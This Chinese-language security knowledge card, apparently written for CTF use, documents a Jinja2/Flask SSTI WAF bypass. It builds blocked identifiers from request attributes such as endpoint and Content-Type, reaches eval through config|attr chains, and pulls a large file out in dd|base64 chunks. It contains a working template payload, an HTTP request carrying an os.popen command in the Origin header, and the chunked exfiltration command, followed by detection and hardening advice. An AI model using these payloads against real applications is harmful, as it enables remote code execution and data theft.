---
id: web-python-ssti-jinja2-request-attribute-char-pool-eval-chunked-exfil
title: Jinja2 SSTI 字符受限：用 request.endpoint.4 取 _、request.mimetype（Content-Type）逐字符拼出 class/init/globals/builtins，config|attr 取 eval 执行命令并 dd+base64 分块外带
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-request-attribute-char-pool-string-build-eval-chunked-exfil
tags:
- ssti
- jinja2
- flask
- python
- waf-bypass
- string-construction
- request-object
- eval
- exfiltration
- ctf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1024
  verified_at: '2026-12-10T04:00:43+08:00'
  notes: 已对照原文与截图核对：图35 request.endpoint.4~request.endpoint.4 回显 __（endpoint 为 r3al_ins1de_th0ught）；图36 用 Content-Type 字符池逐位拼 class 的脚本；图38/39 config|attr 链经 __class__/__init__/__builtins__/__getitem__ 取到 built-in function eval；图40 Origin 中 popen(id) 执行；图41 ls -l 显示 /flag_h3r3 20236270 字节（约20MB），与正文 dd bs=1 count=50000 skip 分块 base64 外带一致。request.mimetype/request.origin/request.referrer 字符池说法与原文一致。dedup 与既有 request.method 键/切片卡为同类不同构造，related 非同一链；未本机复跑；原文未给版本。
url: /docs/web/python/ssti/web-python-ssti-jinja2-request-attribute-char-pool-eval-chunked-exfil/
draft: false
kb_aliases:
- request.mimetype 拼字符
- request.endpoint.4 下划线
- Content-Type 字符池
- config attr eval
- dd base64 分块外带大文件
---

## 一句话结论

在 Jinja2/Flask 的 SSTI 中，当 WAF 禁用了大量字符（引号、下划线、常用关键字等）时，可以把 Flask `request` 对象当作「字符池」：`request.endpoint.4` 取当前 endpoint 函数名的第 5 个字符（如 `r3al_ins1de_th0ught` 的下划线），`request.mimetype.N` 逐位取攻击者自设的 Content-Type 字符，`request.origin` 则作为任意字符串载体；用 Jinja2 的 `~` 拼接这些单字符构造出 `__class__`/`__init__`/`__globals__`/`__builtins__`/`eval` 等被过滤标识符，经 `config|attr(...)|attr(...)` 链拿到 `eval`，再执行 Origin 头里的 Python 代码；大 flag 用 `dd bs=1 count/skip | base64` 分块回传。

## 原理

- **字符池来源**：
  - `request.endpoint` 是当前路由的 endpoint 函数名（本例 `r3al_ins1de_th0ught`），其第 4 个下标字符是 `_`；该字符不可控但固定可用，配合两个 `~` 拼出 `__`。
  - `request.mimetype` 来自请求 `Content-Type` 头，攻击者可任意设置，`request.mimetype.0`、`.1`……按字符串下标取单字符；把需要的字母排进 Content-Type，即可按索引取用。
  - `request.origin` 来自 `Origin` 头，可写入任意 Python 代码字符串，作为最终 eval 的参数。
- **为什么能绕 WAF**：WAF/黑名单检查的是模板源码字面量，被禁的 `_`、引号、`class` 等不会出现在输入里；`~` 拼接与属性下标在渲染期求值，运行时字符串才还原为敏感标识符。
- **链构造**：`{%set aa=xx~request.mimetype.0~...~xx%}` 先拼出 `__class__` 等；再用 `{%print(config|attr(aa)|attr(bb)|attr(cc)|attr(dd)(ff))(request.origin))%}`（`dd`=builtins、`ff`=getitem、参数 `eval`）取到内建 eval，eval 执行 Origin 中的 `__import__('os').popen('id').read()`。
- **等价最终链**：`config|attr('__class__')|attr('__init__')|attr('__builtins__')|attr('__getitem__')('eval')`。
- **大文件外带**：flag 文件极大（约 20MB），不能一次回显；在命令里用 `dd if=/flag_h3r3 bs=1 count=50000 skip=N 2>/dev/null | base64` 分块读取并 base64 编码，脚本按 50000 字节步进循环请求，拼接后还原。
- **说明**：文章指出该题 WAF 只限制模块导入等，未限制 `eval` 环境；备用链 `().__class__.__base__.__subclasses__()[104].load_module("sys").modules['eval'](...)` 可加载被删模块，但被 WAF 拦截。

## 触发条件

- Flask + Jinja2 模板渲染用户可控内容（SSTI），模板上下文暴露 `config`/`request` 等对象。
- WAF 以字符/关键字黑名单为主，未在渲染后做 AST/语义检测，且禁用了引号/下划线/部分关键字。
- 请求头（Content-Type/Origin 等）能到达模板上下文且不被过滤。
- 模板内可利用 `attr`/下标/`~` 拼接等 Jinja2 语法。

## 利用步骤

1. 确认 SSTI；探测 WAF 禁用字符（`_`、`'`、`"`、`.`、`class` 等）。
2. 探测可用字符池：`{{request.endpoint}}` 找带下划线的函数名并确定下标；把需要的字符写入 `Content-Type`，用 `{{request.mimetype}}`/下标验证可取。
3. 用 `{%set 名=xx~request.mimetype.0~...~xx%}` 拼出 `class`、`init`、`globals`、`builtins`、`getitem`、`eval` 等变量（`xx=request.endpoint.4~request.endpoint.4` 即 `__`）。
4. 用 `config|attr(变量)|attr(变量)...` 取到 eval，并 `(eval)(request.origin)` 执行 Origin 中的代码。
5. 读取/写入文件；对超大 flag 用 `dd bs=1 count=50000 skip=N | base64` 分块，脚本循环拼接。
6. 备用：`request.args`/`request.referrer` 亦可作字符池；`set`/`print` 可用时优先缩短 payload。

## PoC

```jinja2
{%set xx=request.endpoint.4~request.endpoint.4%}
{%set aa=xx~request.mimetype.0~request.mimetype.1~request.mimetype.2~request.mimetype.3~request.mimetype.4~xx%}
{%print((config|attr('__class__')|attr('__init__')|attr('__builtins__')|attr('__getitem__')('eval'))(request.origin))%}
```

```http
GET /H3dden_route?My_ins1de_w0r1d=Follow-your-heart-{%set ...}{%print(...)%} HTTP/1.1
Content-Type: classinitglobalsbuiltinsevalbasesubclassesgetitem
Origin: __import__('os').popen('id').read()
```

分块外带：

```python
cmd = f"dd if=/flag_h3r3 bs=1 count=50000 skip={skip} 2>/dev/null | base64"
# Origin: __import__('os').popen('...').read()
```

说明：以上为文章链路的精简还原，变量名/下标按目标 endpoint 与 Content-Type 调整；未在本机复跑。

## 变体与关联

- 字符串拼接/关键字拆分绕过见 [[web-generic-ssti-waf-string-concat-eq-globals-bypass]]；本卡新增「从 request 属性生成字符池」这一维度。
- `attr()` 与十六进制参数绕过见 [[web-python-ssti-jinja2-waf-bypass-hex-attr-args]]；全角数字绕过见 [[web-python-ssti-jinja2-fullwidth-digit-index-bypass]]。
- 通用入口：`request.args.x`、`request.cookies`、`request.headers`、`request.referrer` 都可作为字符/字符串来源；只要服务端把 request 暴露给模板。
- 边界：Jinja2 SandboxedEnvironment、AST/语义级 WAF、request 对象被移除、模板禁用 `attr`/`set`/`print` 时需换链；头部字符在网关处可能被改写/截断。

## 检测与防御

- **修复**：不要渲染用户可控模板；使用固定模板 + 参数；Jinja2 使用 SandboxedEnvironment，禁止 `attr`、`set`、`print` 等危险结构（按需）。
- **WAF**：在渲染后/归一化后检测，而不是只查字面；对 `request.`、`|attr`、`~` 串联、`{%set` 等结构做语义识别。
- **检测**：Content-Type/Origin/Referer 等头部异常长且含 `classinitglobals` 等拼接字符；模板请求出现大量 `request.mimetype.N` 下标；命令执行痕迹（dd/base64/popen）。
- **加固**：剥离模板上下文中的 request/config；限制响应大小与命令执行；对超大文件读取行为告警。
